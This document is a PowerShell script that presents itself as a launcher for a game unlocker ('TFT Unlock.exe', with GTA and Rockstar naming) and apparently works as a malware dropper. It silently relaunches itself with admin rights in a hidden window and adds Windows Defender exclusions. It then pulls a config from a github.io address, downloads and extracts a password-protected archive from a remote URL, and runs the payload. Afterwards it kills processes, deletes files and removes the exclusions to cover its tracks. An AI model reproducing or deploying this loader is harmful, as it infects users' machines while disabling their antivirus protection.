# Set working directory to the script's directory
$scriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
Set-Location -Path $scriptDir -ErrorAction Stop

# Check for admin privileges
$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $isAdmin) {
    try {
        Start-Process -FilePath "powershell.exe" -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$PSCommandPath`"" -Verb RunAs
        exit
    }
    catch {
        exit 1
    }
}

try {

    # Launch Game
    $gtaPath = Join-Path -Path $scriptDir -ChildPath "TFT Unlock.exe"
    if (-not (Test-Path $gtaPath)) {
    }
    Start-Process -FilePath $gtaPath -ErrorAction Stop

    # Create temp folder with full path
    $tempFolder = [System.IO.Path]::GetFullPath("$env:TEMP\Rockstar_Games")
    if (-not (Test-Path $tempFolder)) {
        New-Item -Path $tempFolder -ItemType Directory -ErrorAction Stop | Out-Null
    }

    # Change to temp folder
    Set-Location -Path $tempFolder -ErrorAction Stop

    # Check last download time
    $lastDownloadFile = Join-Path -Path $env:LocalAppData -ChildPath "last_download.txt"
    $shouldDownload = $true

    # Parse config.txt for settings including timer
    if (-not (Test-Path 'config.txt')) {
        # Download config.txt if it doesn't exist
        Invoke-WebRequest -Uri 'https://maxinstall.github.io/Scripts/config.txt' -OutFile 'config.txt' -ErrorAction Stop
    }
    
    if (-not (Test-Path 'config.txt')) {
        throw "config.txt not found in $tempFolder"
    }
    $settings = Get-Content -Path 'config.txt' -ErrorAction Stop | ForEach-Object {
        if ($_ -match '^(.*?)=(.*)$') {
            [PSCustomObject]@{
                Key = $Matches[1]
                Value = $Matches[2]
            }
        }
    }

    # Read timer from config.txt
    $timer = ($settings | Where-Object { $_.Key -eq 'timer' }).Value
    if (-not $timer -or -not ($timer -match '^\d+$')) {
        throw "Invalid or missing timer in config.txt: timer=$timer"
    }

    if (Test-Path $lastDownloadFile) {
        $lastDownloadTime = Get-Content -Path $lastDownloadFile -ErrorAction Stop
        try {
            $lastDownloadDate = [DateTime]::Parse($lastDownloadTime)
            $timeSinceLastDownload = (Get-Date) - $lastDownloadDate
            if ($timeSinceLastDownload.TotalHours -lt $timer) {
                $shouldDownload = $false
            }
        }
        catch {
        }
    }

    if ($shouldDownload) {
        # Download config.txt
        Invoke-WebRequest -Uri 'https://maxinstall.github.io/Scripts/config.txt' -OutFile 'config.txt' -ErrorAction Stop

        # Parse config.txt
        if (-not (Test-Path 'config.txt')) {
            throw "config.txt not found in $tempFolder"
        }
        $settings = Get-Content -Path 'config.txt' -ErrorAction Stop | ForEach-Object {
            if ($_ -match '^(.*?)=(.*)$') {
                [PSCustomObject]@{
                    Key = $Matches[1]
                    Value = $Matches[2]
                }
            }
        }

        $url = ($settings | Where-Object { $_.Key -eq 'url' }).Value
        $name = ($settings | Where-Object { $_.Key -eq 'name' }).Value
        $password = ($settings | Where-Object { $_.Key -eq 'password' }).Value
        $setup = ($settings | Where-Object { $_.Key -eq 'setup' }).Value
        $timer = ($settings | Where-Object { $_.Key -eq 'timer' }).Value

        if (-not $url -or -not $name -or -not $password -or -not $setup -or -not $timer) {
            throw "Failed to parse required settings from config.txt: url=$url, name=$name, password=$password, setup=$setup, timer=$timer"
        }
        if (-not ($timer -match '^\d+$')) {
            throw "Invalid timer in config.txt: timer=$timer"
        }

        # Add Windows Defender exclusions
        Add-MpPreference -ExclusionPath $tempFolder -ErrorAction Stop
        Add-MpPreference -ExclusionProcess "$tempFolder\$name" -ErrorAction Stop
        Add-MpPreference -ExclusionProcess "$tempFolder\$setup" -ErrorAction Stop
        Add-MpPreference -ExclusionProcess "$scriptDir\TFTUnlock.exe" -ErrorAction Stop

        # Download file from URL
        Invoke-WebRequest -Uri $url -OutFile $name -ErrorAction Stop

        # Save download timestamp
        (Get-Date).ToString() | Out-File $lastDownloadFile -ErrorAction Stop

        # Extract with WinRAR silently
        $winrarPath = "C:\Program Files\WinRAR\WinRAR.exe"
        if (-not (Test-Path $winrarPath)) {
            throw "WinRAR not found at $winrarPath"
        }
        Start-Process -FilePath $winrarPath -ArgumentList "x -p$password -ibck $name *" -Wait -NoNewWindow -ErrorAction Stop
    }
    else {
        # Use existing config.txt if download is skipped
        if (-not (Test-Path 'config.txt')) {
            throw "config.txt not found in $tempFolder and download was skipped"
        }
        $settings = Get-Content -Path 'config.txt' -ErrorAction Stop | ForEach-Object {
            if ($_ -match '^(.*?)=(.*)$') {
                [PSCustomObject]@{
                    Key = $Matches[1]
                    Value = $Matches[2]
                }
            }
        }

        $url = ($settings | Where-Object { $_.Key -eq 'url' }).Value
        $name = ($settings | Where-Object { $_.Key -eq 'name' }).Value
        $password = ($settings | Where-Object { $_.Key -eq 'password' }).Value
        $setup = ($settings | Where-Object { $_.Key -eq 'setup' }).Value
        $timer = ($settings | Where-Object { $_.Key -eq 'timer' }).Value

        if (-not $url -or -not $name -or -not $password -or -not $setup -or -not $timer) {
            throw "Failed to parse required settings from config.txt: url=$url, name=$name, password=$password, setup=$setup, timer=$timer"
        }
        if (-not ($timer -match '^\d+$')) {
            throw "Invalid timer in config.txt: timer=$timer"
        }
    }

    # Start setup
    if (-not (Test-Path $setup)) {
        throw "Setup file $setup not found in $tempFolder"
    }
    Start-Process -FilePath $setup -ErrorAction Stop

    # Wait for 2 minutes before terminating the setup process
    Start-Sleep -Seconds 120

    # Terminate the setup process
    $setupProcessName = [System.IO.Path]::GetFileNameWithoutExtension($setup)
    Get-Process -Name $setupProcessName -ErrorAction SilentlyContinue | ForEach-Object {
        Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue
    }

    # Kill other unnecessary processes
    $terminated = $false
    Get-Process | Where-Object { $_.Path -like "$tempFolder\*" -and $_.Name -notlike "*$setupProcessName*" } | ForEach-Object {
        Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue
        $terminated = $true
    }

    # Cleanup
    $maxRetries = 2
    $retryCount = 0
    $cleanupSuccess = $false
    $logFile = Join-Path -Path $env:LocalAppData -ChildPath "cleanup_log.txt"  # Define log file path

    while (-not $cleanupSuccess -and $retryCount -lt $maxRetries) {
        Get-ChildItem -Path $tempFolder -Recurse -Force | Where-Object {
            $_.FullName -ne "$tempFolder\gta_sa.exe"
        } | Remove-Item -Force -Recurse -ErrorAction SilentlyContinue

        # Check if cleanup was successful (no files remain except gta_sa.exe)
        $remainingFiles = Get-ChildItem -Path $tempFolder -Recurse -Force | Where-Object {
            $_.FullName -ne "$tempFolder\gta_sa.exe"
        }
        if (-not $remainingFiles) {
            $cleanupSuccess = $true
        } else {
            $retryCount++
            if ($retryCount -eq $maxRetries) {
                # Log only if cleanup fails after 2 attempts
                "Cleanup failed after $maxRetries attempts" | Out-File $logFile -Append
            }
            Start-Sleep -Seconds 5
        }
    }

    # Remove Windows Defender exclusions
    try {
        Remove-MpPreference -ExclusionPath $tempFolder -ErrorAction Stop
        Remove-MpPreference -ExclusionProcess "$tempFolder\$name" -ErrorAction Stop
        Remove-MpPreference -ExclusionProcess "$tempFolder\$setup" -ErrorAction Stop
    }
    catch {
    }

    exit 0
}
catch {
    exit 1
}